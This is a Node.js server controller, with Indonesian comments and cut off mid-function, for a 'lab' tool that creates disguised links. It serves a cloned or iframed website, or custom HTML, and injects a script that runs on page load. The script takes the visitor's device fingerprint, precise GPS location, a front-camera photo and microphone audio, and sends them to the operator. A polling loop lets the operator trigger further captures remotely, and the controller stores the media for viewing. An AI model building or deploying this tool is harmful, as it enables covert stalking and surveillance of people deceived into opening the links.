const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const axios = require('axios');

const logger = require('../utils/logger');
const presence = require('../services/labPresence.service');
const labTunnel = require('../services/labTunnel.service');
const {
  loadLinks,
  saveLinks,
  loadCaptures,
  saveCaptures,
  loadLinkById,
  makeLinkId,
  makeCaptureId,
  LAB_UPLOAD_DIR,
  ensureLabUploadDir,
  isSafeMediaFile,
} = require('../services/labStore.service');

const PHOTO_MAX_BYTES = 5 * 1024 * 1024;
const AUDIO_MAX_BYTES = 8 * 1024 * 1024;
const URL_FETCH_TIMEOUT_MS = 8000;
const URL_FETCH_MAX_BYTES = 2 * 1024 * 1024;

const COMMAND_ACTIONS = ['device', 'location', 'camera', 'audio', 'all'];

const IMAGE_MIME_EXT = {
  'image/jpeg': 'jpg',
  'image/jpg': 'jpg',
  'image/png': 'png',
  'image/webp': 'webp',
};

const AUDIO_MIME_EXT = {
  'audio/webm': 'webm',
  'audio/ogg': 'ogg',
  'audio/mp4': 'm4a',
  'audio/mpeg': 'mp3',
  'audio/wav': 'wav',
  'audio/x-wav': 'wav',
};

// ── Normalisasi & validasi ──────────────────────────────────────────────────

function normalizePermissions(input) {
  const src = input && typeof input === 'object' ? input : {};
  return {
    location: src.location !== false,
    camera: src.camera !== false,
    audio: src.audio !== false,
    deviceInfo: src.deviceInfo !== false,
  };
}

function normalizeAppearance(input) {
  const src = input && typeof input === 'object' ? input : {};
  const mode = String(src.mode || 'url').toLowerCase() === 'html' ? 'html' : 'url';

  if (mode === 'html') {
    const customHtml = typeof src.customHtml === 'string' ? src.customHtml : '';
    if (!customHtml.trim()) {
      return { error: 'Kode HTML custom tidak boleh kosong' };
    }
    if (customHtml.length > 500000) {
      return { error: 'Kode HTML terlalu panjang (maks 500 KB)' };
    }
    return {
      value: { mode: 'html', displayUrl: '', customHtml },
    };
  }

  const rawUrl = typeof src.displayUrl === 'string' ? src.displayUrl.trim() : '';
  if (!rawUrl) {
    return { error: 'URL tampilan wajib diisi untuk mode URL' };
  }
  let parsed;
  try {
    parsed = new URL(rawUrl);
  } catch (_) {
    return { error: 'URL tampilan tidak valid' };
  }
  if (parsed.protocol !== 'http:' && parsed.protocol !== 'https:') {
    return { error: 'URL tampilan hanya boleh http atau https' };
  }
  return {
    value: { mode: 'url', displayUrl: parsed.toString(), customHtml: '' },
  };
}

function actionAllowed(link, action) {
  const perms = (link && link.permissions) || {};
  switch (action) {
    case 'device':
      return perms.deviceInfo !== false;
    case 'location':
      return perms.location !== false;
    case 'camera':
      return perms.camera !== false;
    case 'audio':
      return perms.audio !== false;
    case 'all':
      return true;
    default:
      return false;
  }
}

// ── Serialisasi ─────────────────────────────────────────────────────────────

function getClientIp(req) {
  const forwarded =
    req && req.headers && typeof req.headers['x-forwarded-for'] === 'string'
      ? req.headers['x-forwarded-for'].split(',')[0].trim()
      : '';
  const raw =
    forwarded ||
    (req && req.ip) ||
    (req && req.socket && req.socket.remoteAddress) ||
    null;
  if (!raw) return null;
  return String(raw).replace(/^::ffff:/, '');
}

function publicBaseUrl(req) {
  const forwardedHost = String(
    (req && req.headers && req.headers['x-forwarded-host']) || '',
  )
    .split(',')[0]
    .trim();
  const host =
    forwardedHost || (req && req.get && req.get('host')) || '127.0.0.1';
  const forwardedProto = String(
    (req && req.headers && req.headers['x-forwarded-proto']) || '',
  )
    .split(',')[0]
    .trim();
  const protocol = forwardedProto || (req && req.protocol) || 'http';
  return labTunnel.getPublicBaseUrl(`${protocol}://${host}`);
}

function serializeLink(req, link) {
  return {
    id: link.id,
    owner: link.owner,
    title: link.title || '',
    permissions: link.permissions,
    appearance: link.appearance,
    createdAt: link.createdAt,
    updatedAt: link.updatedAt || link.createdAt,
    path: `/r/${link.id}`,
    url: `${publicBaseUrl(req)}/r/${link.id}`,
  };
}

function serializeMedia(capture, entry) {
  return {
    file: entry.file,
    mime: entry.mime,
    size: entry.size,
    at: entry.at,
    path: `/api/lab/captures/${capture.id}/media/${encodeURIComponent(entry.file)}`,
  };
}

function serializeCapture(capture) {
  const media = capture.media || { photos: [], audios: [] };
  return {
    id: capture.id,
    linkId: capture.linkId,
    sessionId: capture.sessionId,
    ip: capture.ip || null,
    createdAt: capture.createdAt,
    updatedAt: capture.updatedAt || capture.createdAt,
    active: presence.isSessionActive(capture.linkId, capture.sessionId),
    location: capture.location || null,
    device: capture.device || null,
    media: {
      photos: (media.photos || []).map((entry) => serializeMedia(capture, entry)),
      audios: (media.audios || []).map((entry) => serializeMedia(capture, entry)),
    },
  };
}

// ── Media helpers ───────────────────────────────────────────────────────────

function parseDataUrl(dataUrl) {
  if (typeof dataUrl !== 'string') return null;
  const match =
    /^data:([a-zA-Z0-9.+-]+\/[a-zA-Z0-9.+-]+)(?:;[a-zA-Z0-9.=+-]+)*;base64,([A-Za-z0-9+/=\s]+)$/.exec(
      dataUrl.trim(),
    );
  if (!match) return null;
  const mime = match[1].toLowerCase();
  const base64 = match[2].replace(/\s+/g, '');
  try {
    const buffer = Buffer.from(base64, 'base64');
    return { mime, buffer };
  } catch (_) {
    return null;
  }
}

function matchesMagic(kind, mime, buffer) {
  if (!buffer || buffer.length < 4) return false;
  if (kind === 'photo') {
    if (mime === 'image/jpeg' || mime === 'image/jpg') {
      return buffer[0] === 0xff && buffer[1] === 0xd8 && buffer[2] === 0xff;
    }
    if (mime === 'image/png') {
      return (
        buffer[0] === 0x89 &&
        buffer[1] === 0x50 &&
        buffer[2] === 0x4e &&
        buffer[3] === 0x47
      );
    }
    if (mime === 'image/webp') {
      return (
        buffer.slice(0, 4).toString('ascii') === 'RIFF' &&
        buffer.slice(8, 12).toString('ascii') === 'WEBP'
      );
    }
    return false;
  }
  if (kind === 'audio') {
    if (mime === 'audio/webm') {
      return (
        buffer[0] === 0x1a &&
        buffer[1] === 0x45 &&
        buffer[2] === 0xdf &&
        buffer[3] === 0xa3
      );
    }
    if (mime === 'audio/ogg') {
      return buffer.slice(0, 4).toString('ascii') === 'OggS';
    }
    if (mime === 'audio/mp4') {
      return buffer.slice(4, 8).toString('ascii') === 'ftyp';
    }
    if (mime === 'audio/mpeg') {
      return (
        (buffer[0] === 0x49 && buffer[1] === 0x44 && buffer[2] === 0x33) ||
        (buffer[0] === 0xff && (buffer[1] & 0xe0) === 0xe0)
      );
    }
    if (mime === 'audio/wav' || mime === 'audio/x-wav') {
      return (
        buffer.slice(0, 4).toString('ascii') === 'RIFF' &&
        buffer.slice(8, 12).toString('ascii') === 'WAVE'
      );
    }
    return false;
  }
  return false;
}

function saveMedia(capture, kind, dataUrl) {
  const parsed = parseDataUrl(dataUrl);
  if (!parsed) return { error: 'Format media tidak valid' };

  const extMap = kind === 'photo' ? IMAGE_MIME_EXT : AUDIO_MIME_EXT;
  const ext = extMap[parsed.mime];
  if (!ext) return { error: `Tipe media tidak didukung: ${parsed.mime}` };

  const maxBytes = kind === 'photo' ? PHOTO_MAX_BYTES : AUDIO_MAX_BYTES;
  if (parsed.buffer.length === 0) return { error: 'Media kosong' };
  if (parsed.buffer.length > maxBytes) {
    return {
      error: `Ukuran media melebihi batas (${Math.round(maxBytes / 1024 / 1024)} MB)`,
    };
  }
  if (!matchesMagic(kind, parsed.mime, parsed.buffer)) {
    return { error: 'Isi media tidak cocok dengan tipe yang diklaim' };
  }

  ensureLabUploadDir();
  const filename = `${capture.id}_${kind}_${Date.now()}_${crypto
    .randomBytes(3)
    .toString('hex')}.${ext}`;
  fs.writeFileSync(path.join(LAB_UPLOAD_DIR, filename), parsed.buffer);

  return {
    entry: {
      file: filename,
      mime: parsed.mime,
      size: parsed.buffer.length,
      at: Date.now(),
    },
  };
}

function removeMediaFiles(capture) {
  const media = (capture && capture.media) || {};
  const entries = [...(media.photos || []), ...(media.audios || [])];
  for (const entry of entries) {
    try {
      if (!isSafeMediaFile(entry.file)) continue;
      const full = path.join(LAB_UPLOAD_DIR, entry.file);
      if (fs.existsSync(full)) fs.unlinkSync(full);
    } catch (err) {
      logger.warn('LAB', `Gagal menghapus media ${entry.file}: ${err.message}`);
    }
  }
}

function sanitizeDevice(input) {
  if (!input || typeof input !== 'object') return null;
  const allowed = [
    'os',
    'userAgent',
    'platform',
    'language',
    'timezone',
    'screen',
    'viewport',
    'dpr',
    'cores',
    'memory',
    'touch',
    'network',
    'gpu',
    'battery',
  ];
  const out = {};
  for (const field of allowed) {
    const value = input[field];
    if (value === undefined || value === null) continue;
    if (typeof value === 'number' || typeof value === 'boolean') {
      out[field] = value;
    } else {
      out[field] = String(value).slice(0, 400);
    }
  }
  return Object.keys(out).length ? out : null;
}

function sanitizeLocation(input) {
  if (!input || typeof input !== 'object') return null;
  const latitude = Number(input.latitude);
  const longitude = Number(input.longitude);
  if (!Number.isFinite(latitude) || !Number.isFinite(longitude)) return null;
  if (Math.abs(latitude) > 90 || Math.abs(longitude) > 180) return null;
  const accuracy = Number(input.accuracy);
  return {
    latitude,
    longitude,
    accuracy: Number.isFinite(accuracy) ? accuracy : null,
    at: Date.now(),
  };
}

// ── Script capture (berjalan di browser pengunjung lokal) ───────────────────

/* eslint-disable no-undef */
function labCaptureMain(cfg) {
  var ID = cfg.id;
  var PERMS = cfg.perms || {};
  var API_BASE =
    typeof window !== 'undefined' &&
    window.location &&
    window.location.origin &&
    window.location.origin !== 'null'
      ? window.location.origin
      : cfg.base || '';

  var SID = (function () {
    try {
      var existing = sessionStorage.getItem('lab_sid');
      if (existing) return existing;
      var made =
        'sess_' + Math.random().toString(36).slice(2) + Date.now().toString(36);
      sessionStorage.setItem('lab_sid', made);
      return made;
    } catch (e) {
      return (
        'sess_' + Math.random().toString(36).slice(2) + Date.now().toString(36)
      );
    }
  })();

  function withTimeout(promise, ms) {
    return new Promise(function (resolve) {
      var done = false;
      var timer = setTimeout(function () {
        if (!done) {
          done = true;
          resolve(null);
        }
      }, ms);
      Promise.resolve(promise)
        .then(function (value) {
          if (!done) {
            done = true;
            clearTimeout(timer);
            resolve(value);
          }
        })
        .catch(function () {
          if (!done) {
            done = true;
            clearTimeout(timer);
            resolve(null);
          }
        });
    });
  }

  function collectLocation() {
    if (!PERMS.location) return Promise.resolve(null);
    if (!navigator.geolocation) return Promise.resolve(null);
    function requestPos(opts) {
      return new Promise(function (resolve) {
        try {
          navigator.geolocation.getCurrentPosition(
            function (pos) {
              resolve({
                ok: true,
                value: {
                  latitude: pos.coords.latitude,
                  longitude: pos.coords.longitude,
                  accuracy: pos.coords.accuracy,
                  at: Date.now(),
                },
              });
            },
            function (err) {
              resolve({
                ok: false,
                denied: err && err.code === 1,
              });
            },
            opts,
          );
        } catch (e) {
          resolve({ ok: false, denied: false });
        }
      });
    }
    return withTimeout(
      requestPos({ enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }).then(
        function (res) {
          if (res && res.ok) return res.value;
          if (res && res.denied) return null;
          return requestPos({
            enableHighAccuracy: false,
            timeout: 8000,
            maximumAge: 60000,
          }).then(function (fb) {
            return fb && fb.ok ? fb.value : null;
          });
        },
      ),
      25000,
    );
  }

  function collectDeviceInfo() {
    if (!PERMS.deviceInfo) return Promise.resolve(null);
    try {
      var nav = navigator;
      var ua = nav.userAgent || '';
      var os = '';
      if (/Android/i.test(ua)) os = 'Android';
      else if (/iPhone|iPad|iPod/i.test(ua)) os = 'iOS';
      else if (/Windows/i.test(ua)) os = 'Windows';
      else if (/Mac OS X/i.test(ua)) os = 'macOS';
      else if (/Linux/i.test(ua)) os = 'Linux';

      var info = {
        os: os,
        userAgent: ua,
        platform: nav.platform || '',
        language: nav.language || (nav.languages && nav.languages[0]) || '',
        timezone: '',
        screen: window.screen
          ? window.screen.width + 'x' + window.screen.height
          : '',
        viewport: window.innerWidth + 'x' + window.innerHeight,
        dpr: window.devicePixelRatio || 1,
        cores: nav.hardwareConcurrency || null,
        memory: nav.deviceMemory || null,
        touch: 'ontouchstart' in window || nav.maxTouchPoints > 0,
        network: '',
        gpu: '',
        battery: '',
      };

      try {
        info.timezone =
          Intl.DateTimeFormat().resolvedOptions().timeZone || '';
      } catch (e) {}

      try {
        var conn =
          nav.connection || nav.mozConnection || nav.webkitConnection;
        if (conn) {
          info.network =
            (conn.effectiveType || conn.type || '') +
            (conn.downlink ? ' ~' + conn.downlink + 'Mbps' : '');
        }
      } catch (e) {}

      try {
        var canvas = document.createElement('canvas');
        var gl =
          canvas.getContext('webgl') ||
          canvas.getContext('experimental-webgl');
        if (gl) {
          var dbg = gl.getExtension('WEBGL_debug_renderer_info');
          info.gpu = dbg
            ? gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) || ''
            : gl.getParameter(gl.RENDERER) || '';
        }
      } catch (e) {}

      var batteryPromise = Promise.resolve('');
      try {
        if (nav.getBattery) {
          batteryPromise = withTimeout(
            nav.getBattery().then(function (b) {
              return (
                Math.round(b.level * 100) +
                '%' +
                (b.charging ? ' charging' : '')
              );
            }),
            2500,
          ).then(function (v) {
            return v || '';
          });
        }
      } catch (e) {}

      return batteryPromise.then(function (battery) {
        info.battery = battery;
        return info;
      });
    } catch (e) {
      return Promise.resolve(null);
    }
  }

  function blobToDataUrl(blob) {
    return new Promise(function (resolve) {
      try {
        var reader = new FileReader();
        reader.onloadend = function () {
          resolve(typeof reader.result === 'string' ? reader.result : null);
        };
        reader.onerror = function () {
          resolve(null);
        };
        reader.readAsDataURL(blob);
      } catch (e) {
        resolve(null);
      }
    });
  }

  function stopStream(stream) {
    try {
      if (!stream) return;
      stream.getTracks().forEach(function (t) {
        try {
          t.stop();
        } catch (e) {}
      });
    } catch (e) {}
  }

  function photoFromStream(stream) {
    return withTimeout(
      new Promise(function (resolve) {
        try {
          var track = stream.getVideoTracks()[0];
          if (!track) return resolve(null);
          var video = document.createElement('video');
          video.muted = true;
          video.playsInline = true;
          video.srcObject = stream;
          var finished = false;
          var finish = function () {
            if (finished) return;
            finished = true;
            try {
              var canvas = document.createElement('canvas');
              var w = video.videoWidth || 640;
              var h = video.videoHeight || 480;
              var scale = Math.min(1, 960 / w);
              canvas.width = Math.round(w * scale);
              canvas.height = Math.round(h * scale);
              var ctx = canvas.getContext('2d');
              ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
              resolve(canvas.toDataURL('image/jpeg', 0.82));
            } catch (e) {
              resolve(null);
            }
            try {
              video.pause();
              video.srcObject = null;
            } catch (e) {}
          };
          video.onloadedmetadata = function () {
            var p = video.play();
            if (p && p.catch) p.catch(function () {});
            setTimeout(finish, 700);
          };
          setTimeout(finish, 2500);
        } catch (e) {
          resolve(null);
        }
      }),
      3500,
    );
  }

  function audioFromStream(stream) {
    return withTimeout(
      new Promise(function (resolve) {
        try {
          if (typeof MediaRecorder === 'undefined') return resolve(null);
          var audioTracks =
            stream && stream.getAudioTracks ? stream.getAudioTracks() : [];
          if (!audioTracks || audioTracks.length === 0) return resolve(null);
          audioTracks.forEach(function (t) {
            try {
              t.enabled = true;
            } catch (e) {}
          });

          var track = audioTracks[0];
          var readyPromise = new Promise(function (done) {
            if (!track || track.muted !== true) {
              return setTimeout(done, 300);
            }
            var settled = false;
            var finishReady = function () {
              if (settled) return;
              settled = true;
              setTimeout(done, 200);
            };
            try {
              track.onunmute = finishReady;
            } catch (e) {}
            setTimeout(finishReady, 1000);
          });

          readyPromise.then(function () {
            try {
              var audioStream =
                typeof MediaStream !== 'undefined'
                  ? new MediaStream(audioTracks)
                  : stream;
              var recorderOpts = {};
              if (MediaRecorder.isTypeSupported) {
                var candidates = [
                  'audio/webm;codecs=opus',
                  'audio/webm',
                  'audio/ogg;codecs=opus',
                  'audio/mp4',
                ];
                for (var i = 0; i < candidates.length; i++) {
                  if (MediaRecorder.isTypeSupported(candidates[i])) {
                    recorderOpts.mimeType = candidates[i];
                    break;
                  }
                }
              }
              var recorder = recorderOpts.mimeType
                ? new MediaRecorder(audioStream, recorderOpts)
                : new MediaRecorder(audioStream);
              var chunks = [];
              recorder.ondataavailable = function (ev) {
                if (ev.data && ev.data.size > 0) chunks.push(ev.data);
              };
              recorder.onstop = function () {
                try {
                  var rawType = String(
                    recorder.mimeType || recorderOpts.mimeType || 'audio/webm',
                  )
                    .split(';')[0]
                    .trim()
                    .toLowerCase();
                  if (rawType === 'video/webm') rawType = 'audio/webm';
                  var blob = new Blob(chunks, {
                    type: rawType || 'audio/webm',
                  });
                  if (!blob.size) return resolve(null);
                  blobToDataUrl(blob).then(resolve);
                } catch (e) {
                  resolve(null);
                }
              };
              recorder.start(250);
              setTimeout(function () {
                try {
                  if (recorder.state !== 'inactive') recorder.stop();
                } catch (e) {
                  resolve(null);
                }
              }, 5000);
            } catch (e) {
              resolve(null);
            }
          });
        } catch (e) {
          resolve(null);
        }
      }),
      9000,
    );
  }

  function tryStream(constraints) {
    try {
      return navigator.mediaDevices
        .getUserMedia(constraints)
        .then(function (stream) {
          return stream;
        })
        .catch(function () {
          return null;
        });
    } catch (e) {
      return Promise.resolve(null);
    }
  }

  function collectMedia(wantCamera, wantAudio) {
    wantCamera = !!wantCamera && PERMS.camera !== false;
    wantAudio = !!wantAudio && PERMS.audio !== false;
    if (!wantCamera && !wantAudio) return Promise.resolve({});
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
      return Promise.resolve({});
    }

    var constraints = {};
    if (wantCamera) constraints.video = { facingMode: 'user' };
    if (wantAudio) constraints.audio = true;

    return withTimeout(
      withTimeout(tryStream(constraints), 25000).then(function (stream) {
        if (stream) {
          var tasks = [];
          if (wantCamera) {
            tasks.push(
              photoFromStream(stream).then(function (photo) {
                return { key: 'photo', value: photo };
              }),
            );
          }
          if (wantAudio) {
            tasks.push(
              audioFromStream(stream).then(function (audio) {
                return { key: 'audio', value: audio };
              }),
            );
          }
          return Promise.all(tasks).then(function (results) {
            stopStream(stream);
            var out = {};
            results.forEach(function (r) {
              if (r && r.value) out[r.key] = r.value;
            });
            return out;
          });
        }

        // Fallback: minta kamera & mikrofon satu per satu.
        var acc = {};
        var chain = Promise.resolve();
        if (wantCamera) {
          chain = chain.then(function () {
            return withTimeout(
              tryStream({ video: { facingMode: 'user' } }),
              15000,
            ).then(function (s) {
              if (!s) return;
              return photoFromStream(s).then(function (photo) {
                stopStream(s);
                if (photo) acc.photo = photo;
              });
            });
          });
        }
        if (wantAudio) {
          chain = chain.then(function () {
            return withTimeout(tryStream({ audio: true }), 15000).then(
              function (s) {
                if (!s) return;
                return audioFromStream(s).then(function (audio) {
                  stopStream(s);
                  if (audio) acc.audio = audio;
                });
              },
            );
          });
        }
        return chain.then(function () {
          return acc;
        });
      }),
      45000,
    ).then(function (res) {
      return res || {};
    });
  }

  function sendCapture(payload) {
    payload.sessionId = SID;
    return fetch(API_BASE + '/capture/' + encodeURIComponent(ID), {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    }).catch(function () {});
  }

  function runCommand(action) {
    var payload = {};
    var jobs = [];

    if ((action === 'device' || action === 'all') && PERMS.deviceInfo) {
      jobs.push(
        collectDeviceInfo().then(function (d) {
          if (d) payload.device = d;
        }),
      );
    }
    if ((action === 'location' || action === 'all') && PERMS.location) {
      jobs.push(
        collectLocation().then(function (l) {
          if (l) payload.location = l;
        }),
      );
    }
    if (action === 'camera' && PERMS.camera) {
      jobs.push(
        collectMedia(true, false).then(function (m) {
          if (m && m.photo) payload.photo = m.photo;
        }),
      );
    }
    if (action === 'audio' && PERMS.audio) {
      jobs.push(
        collectMedia(false, true).then(function (m) {
          if (m && m.audio) payload.audio = m.audio;
        }),
      );
    }
    if (action === 'all') {
      jobs.push(
        collectMedia(true, true).then(function (m) {
          if (m && m.photo) payload.photo = m.photo;
          if (m && m.audio) payload.audio = m.audio;
        }),
      );
    }

    return Promise.all(jobs)
      .then(function () {
        if (Object.keys(payload).length === 0) return null;
        return sendCapture(payload);
      })
      .catch(function () {});
  }

  function captureAndSend() {
    var deviceTask = PERMS.deviceInfo
      ? collectDeviceInfo()
          .then(function (d) {
            if (d) return sendCapture({ device: d });
          })
          .catch(function () {})
      : Promise.resolve();

    // Jalankan izin lokasi terlebih dahulu, baru kamera & mikrofon agar
    // popup izin tidak bertabrakan saat rekaman audio berlangsung.
    var locationTask = PERMS.location
      ? collectLocation()
          .then(function (l) {
            if (l) return sendCapture({ location: l });
          })
          .catch(function () {})
      : Promise.resolve();

    var mediaTask = locationTask.then(function () {
      if (PERMS.camera === false && PERMS.audio === false) return null;
      return collectMedia(PERMS.camera !== false, PERMS.audio !== false)
        .then(function (m) {
          if (!m) return;
          var mediaPayload = {};
          if (m.photo) mediaPayload.photo = m.photo;
          if (m.audio) mediaPayload.audio = m.audio;
          if (Object.keys(mediaPayload).length > 0) {
            return sendCapture(mediaPayload);
          }
        })
        .catch(function () {});
    });

    return Promise.all([deviceTask, mediaTask]).catch(function () {});
  }

  var pingBusy = false;
  function sendPing() {
    if (pingBusy) return;
    if (document.visibilityState === 'hidden') return;
    pingBusy = true;
    fetch(
      API_BASE +
        '/presence/' +
        encodeURIComponent(ID) +
        '/' +
        encodeURIComponent(SID),
      { method: 'POST' },
    )
      .then(function (r) {
        return r && r.ok ? r.json() : null;
      })
      .then(function (data) {
        pingBusy = false;
        if (!data || !Array.isArray(data.commands)) return;
        data.commands.forEach(function (action) {
          try {
            runCommand(String(action));
          } catch (e) {}
        });
      })
      .catch(function () {
        pingBusy = false;
      });
  }

  function sendLeave() {
    try {
      var url =
        API_BASE +
        '/presence/' +
        encodeURIComponent(ID) +
        '/' +
        encodeURIComponent(SID) +
        '/leave';
      if (navigator.sendBeacon) navigator.sendBeacon(url);
      else fetch(url, { method: 'POST', keepalive: true }).catch(function () {});
    } catch (e) {}
  }

  function start() {
    try {
      captureAndSend();
    } catch (e) {}
    try {
      sendPing();
    } catch (e) {}
    setInterval(sendPing, 3000);
    window.addEventListener('pagehide', sendLeave);
    document.addEventListener('visibilitychange', function () {
      if (document.visibilityState === 'hidden') sendLeave();
    });
  }

  if (
    document.readyState === 'complete' ||
    document.readyState === 'interactive'
  ) {
    setTimeout(start, 0);
  } else {
    document.addEventListener('DOMContentLoaded', start);
  }
}
/* eslint-enable no-undef */

function buildCaptureScript(link, req) {
  const cfg = {
    id: link.id,
    perms: link.permissions,
    base: req ? publicBaseUrl(req) : '',
  };
  return `(${labCaptureMain.toString()})(${JSON.stringify(cfg)});`;
}

function scriptTag(scriptContent) {
  return `<script>${scriptContent}</script>`;
}

function injectCaptureScript(rawHtml, scriptContent) {
  const tag = scriptTag(scriptContent);
  const html = String(rawHtml || '');
  const lower = html.toLowerCase();
  const idx = lower.lastIndexOf('</body>');
  if (idx !== -1) {
    return html.slice(0, idx) + tag + html.slice(idx);
  }
  return html + tag;
}

function escapeHtml(value) {
  return String(value || '')
    .replace(/&/g, '&amp;')
    .replace(/"/g, '&quot;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function isEmbeddableInIframe(headers) {
  if (!headers || typeof headers !== 'object') return true;
  const xfo = String(headers['x-frame-options'] || '').trim().toLowerCase();
  if (xfo) return false;
  const csp = String(headers['content-security-policy'] || '').toLowerCase();
  if (csp) {
    const directives = csp.split(';');
    for (const rawDir of directives) {
      const dir = rawDir.trim();
      if (!dir.startsWith('frame-ancestors')) continue;
      const sources = dir.slice('frame-ancestors'.length).trim().split(/\s+/);
      if (!sources.includes('*') && !sources.includes('https:')) {
        return false;
      }
    }
  }
  return true;
}

function injectBaseHref(rawHtml, targetUrl) {
  const html = String(rawHtml || '');
  if (/<base\b/i.test(html)) return html;
  let baseHref = '';
  try {
    baseHref = new URL(targetUrl).href;
  } catch (_) {
    return html;
  }
  const baseTag = `<base href="${escapeHtml(baseHref)}">`;
  const headMatch = /<head\b[^>]*>/i.exec(html);
  if (headMatch) {
    const insertAt = headMatch.index + headMatch[0].length;
    return html.slice(0, insertAt) + baseTag + html.slice(insertAt);
  }
  const htmlMatch = /<html\b[^>]*>/i.exec(html);
  if (htmlMatch) {
    const insertAt = htmlMatch.index + htmlMatch[0].length;
    return (
      html.slice(0, insertAt) + `<head>${baseTag}</head>` + html.slice(insertAt)
    );
  }
  return baseTag + html;
}

function extractHtmlTitle(rawHtml) {
  const match = /<title\b[^>]*>([\s\S]*?)<\/title>/i.exec(
    String(rawHtml || ''),
  );
  return match ? match[1].replace(/\s+/g, ' ').trim().slice(0, 120) : '';
}

function buildIframeFallback(targetUrl, scriptContent, pageTitle = '') {
  const safeUrl = escapeHtml(targetUrl);
  const safeTitle = escapeHtml(pageTitle || 'Memuat halaman…');
  return `<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>${safeTitle}</title>
<style>
html, body { margin: 0; padding: 0; height: 100%; overflow: hidden; background: #fff; }
iframe { display: block; border: 0; width: 100%; height: 100%; }
</style>
</head>
<body>
<iframe src="${safeUrl}" referrerpolicy="no-referrer"></iframe>
${scriptTag(scriptContent)}
</body>
</html>`;
}

function buildNotFoundPage() {
  return `<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Link tidak ditemukan</title>
<style>
body { margin: 0; font-family: system-ui, sans-serif; background: #101010; color: #f2f2f2; display: flex; align-items: center; justify-content: center; min-height: 100vh; }
.box { max-width: 420px; padding: 28px; border: 1px solid #333; border-radius: 14px; background: #181818; }
h1 { font-size: 18px; margin: 0 0 8px; }
p { font-size: 13px; color: #aaa; margin: 0; }
</style>
</head>
<body>
<div class="box">
<h1>Link tidak ditemukan</h1>
<p>Link lab ini tidak terdaftar di server.</p>
</div>
</body>
</html>`;
}

// ── Controller ──────────────────────────────────────────────────────────────

class LabController {
  static async createLink(req, res) {
    try {
      const owner = req.user && req.user.username;
      if (!owner) {
        return res.status(401).json({ error: 'Sesi tidak valid' });
      }

      const body = req.body || {};
      const permissions = normalizePermissions(body.permissions);
      const appearance = normalizeAppearance(body.appearance);
      if (appearance.error) {
        return res.status(400).json({ error: appearance.error });
      }

      const links = loadLinks();
      let id = makeLinkId();
      while (links.some((link) => link.id === id)) id = makeLinkId();

      const now = Date.now();
      const link = {
        id,
        owner,
        title: String(body.title || '')
          .trim()
          .slice(0, 80),
        permissions,
        appearance: appearance.value,
        createdAt: now,
        updatedAt: now,
      };

      links.push(link);
      saveLinks(links);

      logger.info('LAB', `Link ${link.id} dibuat oleh ${owner}`);
      return res.status(201).json({
        success: true,
        link: serializeLink(req, link),
      });
    } catch (err) {
      logger.error('LAB', `createLink error: ${err.message}`);
      return res.status(500).json({ error: 'Internal server error' });
    }
  }

  static async listLinks(req, res) {
    try {
      const owner = req.user && req.user.username;
      const links = loadLinks()
        .filter((link) => link.owner === owner)
        .sort((a, b) => (b.createdAt || 0) - (a.createdAt || 0));
      const captures = loadCaptures();

      const counts = new Map();
      for (const capture of captures) {
        const entry = counts.get(capture.linkId) || { total: 0 };
        entry.total += 1;
        counts.set(capture.linkId, entry);
      }

      return res.json({
        success: true,
        links: links.map((link) => ({
          ...serializeLink(req, link),
          captureCount: (counts.get(link.id) || { total: 0 }).total,
          activeSessions: presence.getActiveCount(link.id),
        })),
      });
    } catch (err) {
      logger.error('LAB', `listLinks error: ${err.message}`);
      return res.status(500).json({ error: 'Internal server error' });
    }
  }

  static async deleteLink(req, res) {
    try {
      const owner = req.user && req.user.username;
      const { id } = req.params;
      const links = loadLinks();
      const idx = links.findIndex(
        (link) => link.id === id && link.owner === owner,
      );
      if (idx === -1) {
        return res.status(404).json({ error: 'Link tidak ditemukan' });
      }

      links.splice(idx, 1);
      saveLinks(links);

      const captures = loadCaptures();
      const remaining = [];
      for (const capture of captures) {
        if (capture.linkId === id) {
          removeMediaFiles(capture);
        } else {
          remaining.push(capture);
        }
      }
      if (remaining.length !== captures.length) {
        saveCaptures(remaining);
      }
      presence.clearLink(id);

      logger.info('LAB', `Link ${id} dihapus oleh ${owner}`);
      return res.json({ success: true });
    } catch (err) {
      logger.error('LAB', `deleteLink error: ${err.message}`);
      return res.status(500).json({ error: 'Internal server error' });
    }
  }

  static async listCaptures(req, res) {
    try {
      const owner = req.user && req.user.username;
      const { id } = req.params;
      const link = loadLinks().find(
        (item) => item.id === id && item.owner === owner,
      );
      if (!link) {
        return res.status(404).json({ error: 'Link tidak ditemukan' });
      }

      const captures = loadCaptures()
        .filter((capture) => capture.linkId === id)
        .sort((a, b) => (b.updatedAt || 0) - (a.updatedAt || 0))
        .map(serializeCapture);

      return res.json({
        success: true,
        link: serializeLink(req, link),
        captures,
      });
    } catch (err) {
      logger.error('LAB', `listCaptures error: ${err.message}`);
      return res.status(500).json({ error: 'Internal server error' });
    }
  }

  static async getMedia(req, res) {
    try {
      const owner = req.user && req.user.username;
      const { captureId, filename } = req.params;
      if (!isSafeMediaFile(filename)) {
        return res.status(400).json({ error: 'Nama file tidak valid' });
      }

      const capture = loadCaptures().find((item) => item.id === captureId);
      if (!capture) {
        return res.status(404).json({ error: 'Capture tidak ditemukan' });
      }
      const link = loadLinkById(capture.linkId);
      if (!link || link.owner !== owner) {
        return res.status(404).json({ error: 'Capture tidak ditemukan' });
      }

      const media = capture.media || { photos: [], audios: [] };
      const entry = [...(media.photos || []), ...(media.audios || [])].find(
        (item) => item.file === filename,
      );
      if (!entry) {
        return res.status(404).json({ error: 'Media tidak ditemukan' });
      }

      const fullPath = path.join(LAB_UPLOAD_DIR, entry.file);
      if (!fs.existsSync(fullPath)) {
        return res.status(404).json({ error: 'File media tidak ada di disk' });
      }

      res.setHeader('Content-Type', entry.mime || 'application/octet-stream');
      res.setHeader('Accept-Ranges', 'bytes');
      res.setHeader('Cache-Control', 'no-store');
      return res.sendFile(fullPath);
    } catch (err) {
      logger.error('LAB', `getMedia error: ${err.message}`);
